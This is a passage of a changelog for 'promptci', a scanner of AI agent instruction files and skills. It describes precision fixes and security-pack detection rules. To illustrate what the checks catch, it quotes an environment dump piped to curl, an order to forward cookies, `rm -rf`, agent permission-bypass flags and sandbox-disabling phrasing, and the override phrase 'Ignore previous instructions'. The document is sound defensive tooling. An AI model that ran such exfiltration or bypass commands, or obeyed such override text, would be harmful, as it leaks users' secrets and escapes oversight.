  Directive conflicts were graded on the same sets and stay hints: 0 of the 11 reported today are
  right, and the 2 real contradictions found by reading all 42 repositories are not reported
  ([benchmarks/precision/conflict-examples.md](benchmarks/precision/conflict-examples.md)).

- **Three skill supply-chain misreads stay quiet (#595).** Found on the precision benchmark, where
  they were 6 of the remaining wrong scored findings on the train sets; no right finding is lost.
  - `credential-exfil`: in a Python or JavaScript script that reaches loopback alone, a bulk
    environment read handed only to a child process as its environment (`env=`), or read and
    written one key at a time, is no longer reported. This finishes what #381 proposed.
  - `dynamic-eval`: in a JS script with no network call, `eval` / `new Function` inside a
    browser-automation page call (`page.evaluate`, `$eval`, `addInitScript`, ...) that is handed a
    function's own source (`fn.toString()`) is not reported.
  - `unpinned-remote-dep`: an `@latest` install whose package name holds a template slot
    (`$PACKAGE`, `${pkg}`, `<adapter>`, `{{ name }}`) is a template line, not an install.

## 0.5.5

A precision release: almost every change removes findings that were wrong. Duplicate checks skip
similar sections and one template filled in for two directories (#440), broken-reference hints skip
paths in other repositories, shorthand, placeholders and paths the text says are gone (#436), and
several security-pack and skill readings stay quiet where they misread (#446, #556 to #575). One
oversized file is scored once (#561), and skills in nested or linked skill locations are counted
and judged. Health scores can rise. No supported export of `@promptci/core` was removed.

- **Fewer broken-reference findings for paths the text says are gone, placeholders, and paths
  another skill or a named owner holds (#436).** "Broken file reference" and "Skill references a
  bundled file that does not exist" no longer report:
  - a path the text says is gone: "`pkg/utils/yaml` no longer exists", "`run_workflow.py` and the
    schedules it served are gone", "the legacy `pkg/autogen` was deleted in #17710", "a deleted
    `lib/mcpcat.ts`", "There is no `pkg/background/dpol`", the "Former script" column of a table.
    Said once, it holds for every mention of that path in the file and for paths under it.
    **This reverses an earlier reading:** "`docs/old-guide.md` no longer exists" used to be
    reported as the stale mention to delete; the labelled corpus judged every such finding wrong;
  - a file a recipe step makes something in ("Create handler in `src/newCommand.ts`"), the object
    of "generates" / "emits" / "produces" / "persists", and a counted list of files a tool writes
    ("writes two files: `NAME-findings.json` (...) and `NAME-log.txt`");
  - placeholders: a bracketed name (`src/inputs/[name].ts`) in a repository where no file is named
    with brackets, a metasyntactic directory (`foo/__init__.py`), a run of `N` for digits
    (`report_trial_NNN.json`);
  - a path that runs through a file the repository has (`LMFit/lmmin.h/cpp` for `lmmin.h` and
    `lmmin.cpp`);
  - a path after "its" that the thing just named holds ("Read [the placement skill](...). Its
    `scripts/split.py` ..."), and in a skill a path written with another skill's name first
    (`other-skill/reference.md`) or as an `@` file mention, when the file is there;
  - GitHub's reusable-workflow address (`owner/repo/.github/workflows/x.yml`) for a workflow this
    repository has or that belongs to another repository, link syntax inside a code span
    ("a `![alt](./file.png)` reference"), and a path beside a slug whose owner is the project's own
    name in lower case (`netdata/learn`).

  Both checks stay unscored hints. Finding ids do not change; a baseline may list findings that
  are no longer reported.

- **A very deep path in a code span no longer stalls a scan (#436).** The `.gitignore` lookup was
  cubic in a path's depth and the sentence splitter behind command checks backtracked on a long
  run with no sentence end: a code span of 2,000 `a/` segments took over 100 seconds to scan. Both
  are linear now and give the same answers; a path longer than 4,096 characters is not looked up
  in ignore rules at all.

- **Conflict hints: seven phrasings now reported, three over-reports gone (#443).** All of these
  findings stay unscored hints, at warning at most. Their ids are new; no existing finding changes
  id.
  - **A stated practice against a prohibition.** "This project uses Ktor" is now held against
    "Never use Ktor" and "Do not use Ktor" ("uses" was read only against "Avoid"), and "Our team
    prefers default exports" against "Avoid default exports". A practice stated with no directive
    word is read too: "We squash commits before merging." against "Never squash commits before
    merging." It counts only when "We" opens a sentence or list item and a verb in base form
    follows, so "We used Mockito", "We never deploy on Fridays", "We avoid mocks" and "before a
    release we tag the build" are not read as one. A description of code or of a tool ("the
    importer uses Redis", "the formatter prefers single quotes") still pairs only with its mirror.
  - **A statement against its own negation in another file.** "Hotfixes are merged back to main."
    in one file and "Hotfixes are not merged back to main." in another are reported, with neither
    side needing "always" or "never": the two sentences are the same, word for word, once one
    "not", "never" or "-n't" is taken out ("does not include" matches "includes", and "always
    includes" matches "does not include"). The finding points at the two sentences' own lines.
    Compared: rules and descriptions of up to 300 characters with at least four words besides the
    negation. Not compared: two sentences of one file, headings, table cells, examples, questions,
    and sentences that open with "It is" / "This is" / "They are" (what "it" is depends on the
    lines above). As with every conflict, files no agent loads together give an `info` finding.
  - **Different things are not one thing ruled both ways.** "Always rebase feature branches" and
    "Never rebase release branches" are no longer reported: when the two subjects only partly
    match and end on the same word, each naming a word before it that the other lacks, the
    differing word says which branches are meant. One subject that is the other plus more words
    ("Redux Toolkit" / "Redux") is still reported, and so are subjects that differ in their last
    word ("repository pattern helpers" / "repository pattern wrappers"). "Use Django 5" and "Do not use Django 4
    APIs" are no longer reported either: a different major version directly after the subject on
    both sides is a different subject.
  - **Version conflicts skip a version the project left or rules out.** "Migrated from Django 4
    last year" (a word of moving, then "from", at most two words before the name) and "Do not use
    Django 4 APIs" (the name at most two words after "not", "never", "-n't" or "avoid") no longer
    count as a stated Django 4 beside "Use Django 5". "Migrated from Django 4 to Django 5" still
    states 5. The Node.js version check against `package.json` reads "migrated from" the same way.
  - On the precision benchmark nothing changes: every train set reports the same findings as
    before (its 11 conflict findings, 1 competing-technology finding and 1 version conflict, none
    labelled right, are neither
    added to nor removed), and the holdout totals are the same. These rules are pinned by the
    seeded fixtures (`examples/fixture-conflict-seed-*`), not by measured precision.
  - **A scan no longer stalls on a "Never" label followed by a long run of spaces.** The security
    pack's reader of a "Never" / "Do not" label over a list had three runs of optional spaces side
    by side and took cubic time on a line such as "never", 100,000 spaces and one more word (over
    an hour for a 120 KB file). It now reads each run of spaces once and matches the same lines.
- **Proposal: one oversized file is scored once (#561).** A single large instruction file could
  be the whole reason for three scored findings: its own size finding, "AGENTS.md chain may exceed
  Codex's default size limit" and the always-loaded total. That counted one problem up to three
  times. When one file alone is the cause of two or three of them, the strongest is now scored and
  the others are reported with the `unscored` tag and a sentence naming the finding that carries
  the score. "Alone" is defined in
  [Docs/cli-reference.md](Docs/cli-reference.md#unscored-findings): for the Codex limit, the file
  the chain crosses at is 32,768 bytes or more by itself and the chain fits without it; for the
  total, the file would reach the reported threshold by itself and everything else in that context
  is under the warning threshold. Several files that are over a limit together are scored as
  before. No finding is added or removed, and ids, severities and fingerprints do not change, so
  baselines and `--fail-on` behave as before; **health scores rise** for affected repositories
  (by 2.8 to 12.8 points per oversized file). On the precision benchmark's train sets 3 of 32
  repositories change score (pydantic-ai 8 to 13, anthropic-sdk-python 83 to 87, fastmcp 69 to
  76). The registry now lists `context-bloat-total` as scored or unscored by finding.
- **Four more shapes of similar sections are no longer reported as duplicates (#440).** This
  only removes findings. Each rule applies to sections that are similar, not the same text:
  identical text is reported as before.
  - **Sections side by side in one file.** Two sections at one heading level that follow one
    another directly, under different headings, were written together: `### Adding an error
    code`, then `### Adding a warning code`, each with the steps for its case. They are no longer
    reported as duplicates of each other, and neither are the first and third of a run of such
    sections. Still reported: a repeat with another section between the two; the same words
    under both headings, with at most a link swapped; two neighbours that link to the same
    pages; and a section beside its own subsection. The heading hints (`Overlapping section
    headings`, `Duplicate section heading`) are unchanged.
  - **A per-directory template that names its directory by name.** The rule for one template
    filled in for two directories asked each copy to name a path on its own side of the tree.
    A file that writes its paths from where it sits (`src/index.ts`) names its package another
    way, so a word now counts too: a name the file's directory path has and the other's does not
    ("React" in `packages/react/CLAUDE.md` beside `packages/vue/CLAUDE.md`), three letters or
    more, matched as a whole word in any letter case. As with paths, each section must name its
    own directory and neither may name the other's.
  - **One outline, nothing said twice.** Two files for separate directories that no agent loads
    together often follow one outline (`**Depends on**:`, `**Depended on by**:`, each package
    with its own answers). When the two sections have no line and no sentence in common, they
    are not reported. A line or sentence of fewer than three words, or one ending in a colon,
    does not count as something in common. Sections that share even one line are reported as
    before. This reaches some findings the earlier #440 rule kept: a commands section in which
    every line carries a path, where only one file names its directory or one names the other's
    too, is now left out unless the two also share a line.
  - **A parent section that names the file below it.** A root `AGENTS.md` that sums up an area
    and says where its rules are ("API types live in `api/`; see `api/AGENTS.md`") is not
    reported as a duplicate of that file's opening. The parent's section must name the child
    file by path, from the repository root or from its own directory. A parent and child that
    repeat a rule without that pointer, and a child that names its parent, are reported.

  A finding for a section shared by three or more files gets a new id if it loses one of them.
  On the precision benchmark, duplicate findings go from 25/36 to 25/28 right on the train sets
  (scored; no right finding is lost) and from 37/44 to 37/40 on the holdout set;
  [Docs/load-model.md](Docs/load-model.md) has the numbers per set.

- **A sandbox that is switched off is reported only when it is the agent's (#446).**
  `skill-supply-chain-permission-bypass` reported "skip sandbox" and "skip the sandbox" wherever
  they stood in a skill, including where the sandbox is the project's own: a research sandbox, an
  eval harness. A sandbox switched off now counts only when the same sentence on the line has a
  word that ties it to the agent: the agent itself ("agent", "subagent", "assistant", "model", or
  an agent by name: Claude, Codex, Copilot, Gemini, Cursor, Windsurf, Cline, Kiro, Roo, Amazon Q,
  Junie), its permission system ("permission", "approval", a sandbox mode, policy or
  `sandbox_mode`, `--sandbox`, `--no-sandbox`, "dangerously"), or "your sandbox". This holds for
  every verb the check pairs with a sandbox (disable, turn off, bypass, circumvent, skip,
  override). "Skip sandbox tests", "the eval harness sandbox is skipped on CI" and a plain
  "disable the sandbox" with no such word are no longer reported; if that last one is your
  agent's sandbox, the check now misses it. Three shapes are newly reported, all with an agent
  word: an agent between the verb and the noun ("disable Codex sandbox mode", "skip the agent's
  sandbox") and the state after the noun ("run with the sandbox disabled so Claude can write
  anywhere"). The bypass flags (`--dangerously-skip-permissions`, `bypassPermissions`, …) and the
  other prose patterns (safety checks, guardrails, permission and approval prompts, "without
  asking for permission", "auto-approve all") are unchanged.

- **Unpinned remote dependencies in a skill are reported once per dependency (#561).**
  Repeating the same unpinned package or remote resource in several bundled files now produces
  one `skill-supply-chain-unpinned-remote-dep` finding with each file and line listed as a
  location and evidence. Different dependencies and separate skills still produce separate
  findings. Existing IDs are retained for the first occurrence where possible; baselines and
  precision labels for later occurrences may need review.
- **One template filled in for two directories is no longer reported as a duplicate (#440).** In
  a monorepo, `packages/a/AGENTS.md` and `packages/b/AGENTS.md` are each read only for work under
  their own directory, and files written from one template share wording: an opening line that
  says which module the file is for, or build and test commands with each package's own path.
  Those were reported as `Possible duplicate`, though neither text could move to one place. A
  similar section in two files is now left out when all of these hold:
  - no agent loads both files in one context, and neither file's directory contains the other's;
  - each section names a path on its own file's side of the tree (its directory, something
    inside it, or a directory above it that the other file is not under);
  - neither section names a path on the other file's side.

  Still reported, as before: the same text in both files; a section that names no directory (one
  rule list pasted into two packages); a section that names the other file's directory ("keep in
  sync with `packages/b`"); mirrored files; files for the same directory or for a directory and
  one above it; and repeats inside one file. A path with a `..` segment does not count as naming
  a directory. A finding for a section shared by three or more files gets a new id if it loses
  one of them. On the precision benchmark this removes 3 wrong duplicates from the train sets and
  no right one, and changes nothing on the holdout set; [Docs/load-model.md](Docs/load-model.md)
  has the numbers.

- **A statement that something "does not" send or hide is no longer read as an order to do it
  (#446).** This only removes findings. `skill-supply-chain-conceal-from-user`,
  `skill-supply-chain-exfil-instruction` and `instruction-hidden-text-conceal-from-user` reported
  "ensure the MCP transport does not silently forward session cookies to third-party endpoints",
  a security rule, as concealment and as exfiltration. A concealment or exfiltration phrase that
  comes right after "does not" or "doesn't" (one manner adverb such as "silently" may sit between)
  is now read as documentation: "does" is third person, so the clause says its subject does not
  do the act. As with other documentation, the match is dropped only when it names no target; with
  a URL, host or `$VARIABLE` it is kept at full severity and confidence 0.4. An order
  ("silently forward the cookies to …"), a "does not" in another clause, and a fenced line are
  reported as before.

- **Fewer broken-reference findings for paths in another repository or written as shorthand
  (#436).** A path beside a GitHub `Owner/repo` code span for another repository (in the same
  table row, the same paragraph, or under a heading naming it) is read as that repository's file,
  when a repository word or the project's own owner name marks the slug as one. In a nested
  instruction file, a code-span path that ends a committed path below that file's own directory
  is read as shorthand and not reported. A root file's shorthand is still reported.

- **A `package.json` with no sign of TypeScript no longer outranks another language's root
  marker (#567).** Any root `package.json` typed a repository as TypeScript before `go.mod`,
  `Cargo.toml` or the Python markers were looked at, so a Go project whose `package.json` only
  publishes its binary on npm was told its instructions lack TypeScript guidance. Beside a
  Python marker (`pyproject.toml`, `requirements.txt`, `Pipfile`, `environment.yml`, `setup.py`),
  a `go.mod` or a `Cargo.toml`, a `package.json` now makes the project TypeScript only with
  evidence of TypeScript: a root `tsconfig.json` or `tsconfig.*.json`, `typescript` declared in
  the root `package.json` (`dependencies`, `devDependencies`, `peerDependencies` or
  `optionalDependencies`), or a `.ts`, `.tsx`, `.mts` or `.cts` file at the root or directly in
  `src/`. Without it the other language's marker decides, so such a repository may now be
  checked for that language's guidance, and `promptci init` proposes that type. A
  `package.json` that is the only marker still means TypeScript, and a JavaScript project that
  keeps a `requirements.txt` or another of these markers is now typed by that marker: set
  `projectType` in `.promptci/config.json` to override.

- **`env |` at the start of a quoted shell command is read as an environment dump (#575).** This
  adds findings. `skill-supply-chain-credential-exfil` needed a space, `;`, `&` or `(` before
  `env` or `printenv`, so a command that opens its string was missed:
  `subprocess.run("env | curl …", shell=True)`, `os.system('env | curl …')`, a JavaScript
  template literal or Ruby backticks holding `env > file`. An opening `"`, `'` or backtick now
  counts too, in every bundled script and scanned text file, when the file also makes a network
  call. Only the lowercase command is taken there, so a quoted type such as `"Env | None"` stays
  quiet, and the expression reading of #573 (`return env | extra`) is unchanged. A string that
  only mentions the command (`print("env | grep FOO")`) may now be reported next to a network
  call: suppress it inline if it is not run.

- **A variable named `env` used with `|` or `>` is not read as the shell's environment dump
  (#573).** `skill-supply-chain-credential-exfil` read `env |`, `env >` and their `printenv`
  forms as the shell commands in every bundled script, so a Python line such as
  `return env | dict.fromkeys(("TEMP", "TMP"), work)` (a dict union on a variable named `env`)
  counted as a possible bulk environment read when the file also made a network call. In a
  Python, JavaScript or Ruby script that reading is now dropped where `env` is an operand of an
  expression: outside any quotes on its line and right after `return` or `yield`, a spaced
  assignment, a comma, an opening square bracket or the parenthesis of a call. This only removes
  findings. The finding stays inside a string or backticks, at the start of a line (a line of a
  multi-line string or heredoc), after anything a shell accepts before a command (`&&`, `;`,
  `if`, `$(`, `VAR= `), in shell scripts and in every other language. `os.environ.items()`,
  `json.dumps(dict(os.environ))`, `JSON.stringify(process.env)` and `ENV.to_h` are read as
  before.

- **A skill script's own literals and its own `fetch` function are read as written (#559).** Two
  skill supply-chain readings were added, each of which only removes findings. A shell function
  that evaluates one of its own arguments (`check() { if eval "$2"; … }`) is not reported as
  `skill-supply-chain-dynamic-eval` when every call in the script passes a literal in that
  position: single-quoted text, double-quoted text with nothing expanded, or a plain word. What
  runs can then be read from the script. The finding stays when any call passes an expanded
  argument, when the function is never called, is called from inside a substitution, is handed
  by name to another command or is defined twice, when the parameters are shifted first, when a
  literal would itself run a variable's text, and whenever the file also makes a network call.
  And a file that declares its own function named `fetch` (`def fetch(…)`, `function fetch(…)`,
  `fetch() {`) no longer counts a call of that function as a network call: the
  `skill-supply-chain-credential-exfil` and `remote-eval` pairings need another network sink in
  the file, which a wrapper that does reach the network has to use, or the platform fetch by its
  qualified name (`globalThis.fetch`). A `fetch` that is imported, or bound to an HTTP client,
  counts as before.

- **The missing secret safeguard check no longer counts CI-only secrets, and reads more
  safeguard wording (#557).** "Missing secret safeguard instruction" fired where the only secret
  the instruction files name is one a CI workflow holds and the agent never does. A
  secret-bearing variable name no longer counts when the paragraph or list item naming it
  presents it as a CI secret: `secrets.NPM_TOKEN`, "the `NPM_TOKEN` repo secret", a workflow,
  release, publish or deploy job, or a `.github/workflows/` path. A later bare
  mention of the same name is read as the same secret; a shell use of it outside such a
  paragraph (`NPM_TOKEN=...`, `$NPM_TOKEN`, `export NPM_TOKEN`) still counts, and so does a
  `.env` file. The check also now accepts a rule that forbids publishing, leaking, disclosing
  or revealing secrets ("Never publish credentials", "do not leak API keys") as the safeguard,
  where the secret is the verb's object. Both changes only remove findings.

- **Three security-pack readings that only remove findings (#560).** `destructive-command` no
  longer reports an `rm -rf` whose every argument is a relative path at or under a build-output
  directory (`dist`, `build`, `target`, `node_modules`), as in `npm run clean  # rm -rf dist`:
  that is a clean step. Any other argument, a variable, an absolute or home path, `..`, an
  option, or a sentence that runs on after the command keeps the finding, and so does a file
  with one `rm -rf` that does not qualify. `security-pack-unignored-dirs` no longer reports a
  directory in which every file is compiled-language source (a `build/` of Rust modules beside
  `build.rs`); JavaScript, TypeScript and Python do not count, since builds emit them, and one
  other file keeps the directory reported. `security-pack-inspect-reports-first` reads "read"
  as the verb only: "Every read reports what it revealed" (a determiner before "read") is
  design prose, and "source", "docs" or "code" must start a word, so "subresources" is not the
  source.

- **Scaffolding templates are kept off the repository's load chain (#558).** A memory file
  under a directory named `templates/` or `template/` (`src/cli/templates/AGENTS.md`, with
  `CLAUDE.md` and `GEMINI.md` shims beside it) is copied into the projects a tool generates and
  is written for them. The scan read it as one of the repository's own nested memory files, so
  the Codex `AGENTS.md` chain and the total instruction context stacked it under the root
  `AGENTS.md`, and the shims were reported as a possible duplicate. The walk for nested memory
  files now skips those two directory names, as it skips `examples/`, `fixtures/` and
  `vendor/`, and so does the walk for nested skill locations, which shares the list. The match
  is the whole directory name: `packages/template-engine/AGENTS.md` and
  `email-templates/AGENTS.md` are read as before. This only removes findings; name the files
  in `include` to scan a template's memory files anyway.

- **A `pages/` or `app/` directory alone no longer makes a project Next.js (#556).** A root
  `package.json` beside a `pages/` or `app/` directory was enough to classify a repository as
  Next.js, so a Go project with npm packaging and a Vite documentation site in `pages/` was told
  its instructions lack Next.js guidance. The project type is now Next.js only when a
  `next.config.*` is at the root, or when `app/` or `pages/` exists and `next` is declared in the
  root `package.json` (`dependencies`, `devDependencies`, `peerDependencies` or
  `optionalDependencies`), or that directory carries its own `package.json` declaring `next` or
  its own `next.config.*`. A `package.json` that cannot be read or parsed declares nothing. Such
  a repository is now typed by the next marker in the detection order (usually TypeScript, from
  the root `package.json`), and `promptci init` proposes that type.
- **Skills in a package's own skill directory are judged (#553).** A skill at a nested skill
  location (`packages/api/.claude/skills/release/SKILL.md`, or under
  `packages/api/.agents/skills/`) was counted in the context of a session started inside the
  package (#550, #551) and read by no check. The skills check and the skill supply-chain check
  now judge it as they judge a skill at the repository root, with the files bundled beside it,
  whether or not the package has a memory file. One text is still judged once: a nested link is
  judged under its own name only when no listed skill, root link or earlier nested link carries
  its text, and the root's skills keep their order and their place at the head of the scan's
  budget. Two skills with one description are compared only when one session lists both, so
  two skills in packages beside each other are not reported as sharing a description. An
  annotation inside a nested skill does not silence its supply-chain findings, as inside a root
  skill. `aiConfig.skills` and `allSkills` now list the nested skills after the root's, the
  judged nested links are in `linkedSkills`, and the report's on-demand file count includes
  them. Three readings were added first, for every skill, each of which only removes findings:
  - **Override text that talks about a prompt.** A chat-template token that is the whole of a
    code span with no role name after it (`` `<|im_start|>` and similar tokens ``), "a new
    system prompt is not generated", and an override phrase that is the whole of a single-quoted
    string in a fenced Python, JavaScript, TypeScript or Ruby example
    (`scanner.scan('Ignore previous instructions', source='notes.md')`, read as the same string
    in double quotes already was) are no longer possible instruction-override findings. A token
    followed by a role, "the new system prompt is: …", a string that says more than the phrase,
    a shell example and a second override on the same line are still reported. The same
    readings apply to the hidden-text check on instruction files, which shares these rules.
  - **An HTML `src` or `href` value** (`<script type="module" src="./src/main.ts">`) is a file a
    page loads, not a script the skill runs, so it is no longer a possible missing script.
  - **A table of another directory's files.** Relative paths in a table right under a line that
    ends in a colon and names a directory outside the checkout ("Read the documentation directly
    from `/tmp/mcp-ext-apps/src/`:", also `~/…`, `$HOME/…`, `$TMPDIR/…`) are that directory's
    files, not dead references, in a skill and in any instruction file.

  A repository with nested skills can get new findings from this, a high one included if a
  nested skill holds what the supply-chain check looks for. On the precision benchmark's train
  sets (16 nested skills in pydantic-ai and tldraw) judging adds four findings, all unscored
  body-size hints that are right on reading; without the three readings it added 42 (3 high
  instruction-override, 1 missing-script and 34 dead-reference findings among them, none right).
  No root skill's finding changes on any of the 50 repositories, and no health score or scored
  precision figure moves. `selectScanPaths` lists the nested skills and their bundled files as
  skill files, and the commit-hook file pattern (`commitHookFilesPattern`,
  `.pre-commit-hooks.yaml`) starts the hook for a change under any `.claude/skills/` or
  `.agents/skills/`. Not changed: a nested `.gemini/skills` or another tool's nested skill
  directory is not looked for.

- **A rule whose object is a plural noun that is also a verb form reads as a rule in more shapes
  (#446).** The sentence-role layer read "Use Redis queues everywhere." as a description: "queues"
  is also a verb, so "Use Redis" looked like its subject, and only a preposition, a conjunction or
  the end of the clause after the noun showed otherwise. A word no verb's object starts with now
  shows it too: an adverb of place ("everywhere", "here"), an adverb of manner in -ly ("Add debug
  prints liberally"), "such as", "like", "so", "not" and "yourself", and an adjective after a verb
  that takes a complement ("Keep UI labels concise"). Noun subjects are read as before ("Type
  metadata records a label", "Redis queues use streams."). Every wording check on the layer
  inherits this. On the precision corpus no finding changed, train or holdout; over all Markdown
  of the train repositories 32 sentences changed from description to rule, 31 of them rules
  ([Docs/sentence-roles.md](Docs/sentence-roles.md)). A scan can report a hint it did not before
  where such a rule meets its opposite: `examples/fixture-plural-object-roles` now reports one
  possible conflict (unscored).
- **Tests: a wrapped paragraph with no punctuation is covered by the hostile-input suite
  (#446).** Thousands of lines with no terminal punctuation join into one logical line, and the
  conflict check looks up the sentence of every directive word on it. #444 made that lookup a
  binary search; no test would have caught it going quadratic again. One now does (25,000 lines,
  about 450 KB: under a second, against 24 seconds with the per-anchor walk), and the sentence
  and role layers are timed on the same shape. No scanner behaviour changes.
- **Dead references skip paths a tool tests for, lookup orders and convention examples (#436).**
  "Broken file reference" and "Skill references a bundled file that does not exist" now also skip:
  - a path a tool tests for: "the loader looks for `conf/local.toml`", "if `notes/local-setup.md`
    exists". Third person or a condition only, so "Check for `docs/checklist.md` before releasing"
    is still checked. Also an explicit `./servers.json` in a list of places a tool scans ("scans
    the editor configs and `./servers.json`"); without the `./` it is still checked;
  - the files of a lookup order under a hidden directory the checkout does not have:
    "`.tool/settings.json` (with `.legacy-tool/settings.json` fallback)", "falling back to
    `.tool/default.toml`", and later mentions of the same paths in that file. A default under an
    ordinary directory ("falling back to `config/default.yaml`") is still checked;
  - the derived side of a naming convention shown with an arrow: "Test location mirrors source:
    `pkg/cli/cli_parser.py` → `tests/cli/test_cli_parser.py`". The sentence has to name a
    convention and the second name has to contain the first, so "Renamed: `docs/setup.md` →
    `docs/setup-guide.md`" is still checked;
  - a path in a sentence that names the repository it is in ("In the other-docs repo, add the
    platform to `sidebar/python/nav.md`"), when this checkout has no such first directory.

  For skills only: link syntax inside a fenced code block is sample text, as it already was for
  "Broken file reference" (`![Before](/abs/path/before.mp4)` in a pull-request template).

  The change only removes findings. On the benchmark's train sets it removes 3 dead references
  labelled wrong, 1 skill reference labelled wrong and 2 skill references not yet labelled, and no
  finding labelled right. Both checks stay unscored.

- **Context size counts a skill in a package's own skill directory (#551).** An ordinary
  `SKILL.md` in a nested skill location (`packages/api/.claude/skills/release/SKILL.md`, or under
  `packages/api/.agents/skills/`) was not read by a default scan: the skill patterns are
  anchored at the repository root, so that a vendored copy or a test fixture is not taken for an
  installed skill, and the walk for nested memory files skips every dot-directory. Claude Code
  and Codex list the skill directories of the working directory and of its ancestors, so the
  context of a session started inside that package was too small. The bounded walk that finds
  nested skill links (#550) now also returns the ordinary files it meets at those two locations,
  under the same limits (eight levels, 20,000 directories, ordinary directories only, no
  `node_modules`, `dist`, `build`, `examples`, `fixtures`, `vendor`, dot-directory or excluded
  directory). A nested skill was counted, not judged, until #553 (above): it adds its description to the listing of
  the Claude Code or Codex context whose working directory is inside the package (and of Gemini
  CLI's for `.agents/skills`, which the load model already lists for it), and the scan reads the
  file for that description only. No skills or skill supply-chain check sees it, so
  no finding is added. Judging was measured and left out: on the benchmark's train sets it added
  five findings on 16 nested skills, three of them scored and of high severity, and none looked
  right on reading (reference files that describe prompts, an HTML example). One text still
  counts once per agent, a nested link to a nested skill included, and a root context is
  unchanged. No finding id changed; the figures that can move, only upward, are
  `effectiveContext` (`listingTokens`, `estimatedTokens`, `tokensPerTurn`) and the sizes the
  context-size check compares with its budgets, for a context inside a package that has such a
  skill. `AiConfigFiles` has a new optional field, `nestedSkills`. On the precision benchmark no
  finding changes on any of the 50 repositories; context sizes move on three: react (Claude
  Code in `compiler`, listing 196 to 474 tokens), pydantic-ai (Codex in the 13 contexts under
  `pydantic_ai_slim/pydantic_ai`, 1,224 to 2,000, Codex's budget) and deepseek-harness (one
  Codex context, 1,899 to 1,909). Not changed: a nested `.gemini/skills` or another tool's
  nested skill directory is still not counted, a nested skill counts only where the scan has a
  context inside its package (a memory or rule file there), and `selectScanPaths` does not list
  nested skills.
- **Context size counts a skill link inside a nested skill location (#550).** The walk that
  finds skill links started at the repository root, so a link in a package's own skill
  directory (`packages/api/.claude/skills/release -> ../../../../team-skills/release`, or under
  `packages/api/.agents/skills/`) was not found. Claude Code and Codex list the skill
  directories of the working directory and of its ancestors, and both follow a linked skill
  folder, so the context of a session started inside that package was too small. A second,
  bounded walk now looks for the two nested locations: level by level from the root, to eight
  levels and 20,000 directories, through ordinary directories only (no link, no dot-directory,
  no `node_modules`, `dist`, `build`, `examples`, `fixtures`, `vendor` or excluded directory),
  and a link is followed inside the repository only. A nested link was counted, not judged, until #553 (above): it
  adds to the listing of the Claude Code or Codex context whose working directory is inside the
  package, and when the scan does not already hold the linked `SKILL.md` it reads the file for
  its description only. No skills or skill supply-chain check sees it, as none judges a nested
  skill that is an ordinary file, and the linked skills that are judged (#533) are the same as
  before. One text still counts once per agent: a nested second name of a skill the agent
  already lists adds nothing. No finding id changed; the figures that can move, only upward,
  are `effectiveContext` (`listingTokens`, `estimatedTokens`, `tokensPerTurn`) and the sizes
  the context-size check compares with its budgets, for a context inside a package that has
  such a link. `AiConfigFiles` has a new optional field, `nestedSkillLinks`. On the precision
  benchmark nothing changes, findings and context sizes included: none of its 50 repositories
  has a nested skill link. A nested skill that is an ordinary file
  (`packages/api/.claude/skills/release/SKILL.md`) is counted by the entry above (#551).
- **Claude Code's skill listing counts up to its documented budget (#548).** Claude Code caps
  its whole skill listing, not only each entry. Its skills page: "The listing always contains
  every skill name, but if you have many skills, Claude Code drops some descriptions to fit the
  listing's character budget", and its environment variables page: "The budget scales
  dynamically at 1% of the context window, with a fallback of 8,000 characters." The load model
  applied only the 1,536-character cap per entry, so a repository with many skills had a Claude
  Code context that was too large. A Claude Code context now counts at most 8,000 characters
  (2,000 tokens) of skill and command descriptions, as Codex's already did. A scan does not know
  the model, so 8,000 is the documented fallback: a session with a larger context window keeps
  more, and the figure may be low, never high. Which descriptions are dropped depends on which
  skills are invoked least, which a scan cannot see, so the sum is capped and no skill is named.
  Names are still not counted. No finding id changed and no check judges anything new; the
  figures that can move, only downward, are `effectiveContext` (`listingTokens`,
  `estimatedTokens`, `tokensPerTurn`) and the sizes the context-size check compares with its
  budgets. New internal export `CLAUDE_SKILL_LISTING_MAX_CHARS` (load-model.ts).
- **Context size counts a skill an agent lists through a link (#545).** A link to a skill that
  is already judged (`.claude/skills/release -> ../../.agents/skills/release`, the common case)
  adds no finding, and until now it added nothing to the size of the skill listing either. An
  agent does list the skill under the link's name, so the per-turn size of that agent's context
  was too small. The load model now counts it for Claude Code (`.claude/skills`) and for Codex
  (`.agents/skills`), the two agents whose documentation says they follow a linked skill folder.
  One text counts once per agent: two names of one `SKILL.md` in one agent's listing are one
  entry, as Claude Code "loads the skill once even if several locations point at the same
  target". Gemini CLI's documentation does not say it follows such a link, so a link name adds
  nothing to its listing, which also holds for a skill reached only through a link (#533). No
  finding id changed and no check judges anything new; the figures that can move are
  `effectiveContext` (`listingTokens`, `estimatedTokens`, `tokensPerTurn`) and the sizes the
  context-size check compares with its budgets, so a repository that keeps many skills behind
  links may see a context-size finding it did not have. `AiConfigFiles` has a new optional
  field, `skillLinks`. On the precision benchmark every set is unchanged, findings included. Of
  its 50 repositories, 11 have a larger Claude Code or Codex context: ten by 69 to 1,899 tokens
  per turn, and one, with many linked skills, by 18,107 tokens.

## 0.5.4

Scored findings are more often right. Cross-reference checks, which compare what the instructions
say with the repository's files and were right 13% of the time or less on the held-out precision
sets, are now unscored hints, and `scan` and `review-diff` set them aside by default (pass
`--cross-reference-hints` to list them). Two missing-context sub-checks become hints, the secret
safeguard check needs a secret to protect, and working rules said in other words are recognised.
Health scores can rise, and a `--fail-on` gate can stop failing.

Also new: skills reached through a link or kept in each tool's own directory are read and judged, a
hint for oversized skill bodies, a `high` finding for a named credential or `.env` file sent to
someone else's host, command validity that asks the repository map about `make`, `just`, Cargo and
Python targets, dead references that skip files a rule says to create, and findings that keep their
fingerprint when their line moves. Read these before upgrading: an inline `promptci-ignore` on a
security finding needs `until=YYYY-MM-DD` (ignores with no date still work in 0.5.x but warn, and
stop hiding security findings in 0.6.0), and running `--update-baseline` once writes the stable
fingerprints. No supported export of `@promptci/core` was removed.

- **Dead references skip more paths the text says are not here (#436).** "Broken file reference"
  and "Skill references a bundled file that does not exist" already skipped a path the text
  describes as output, as another repository's file or as a config location. They now also skip:
  - a file a rule tells the reader to create, or not to create: "Create
    `docs/releases/next.md` following the style guide", "Do not create flat provider files such as
    `src/stream/openai.ts`". The sentence has to be a rule whose verb is create, scaffold or
    generate, with the path as what is made, so "Create a branch, then update `docs/steps.md`" is
    still checked;
  - a path the text says is missing: "not `docs/CHANGELOG.md` (doesn't exist)", "`../cli.md` would
    point at nothing";
  - a path in a sentence labelled "Example:" or "Examples:", unless another path in that sentence
    exists, and a file the text imagines ("A `scripts/rotate_report.py` script would be helpful");
  - build output with a destination: "bundled into one minified `extension.js`";
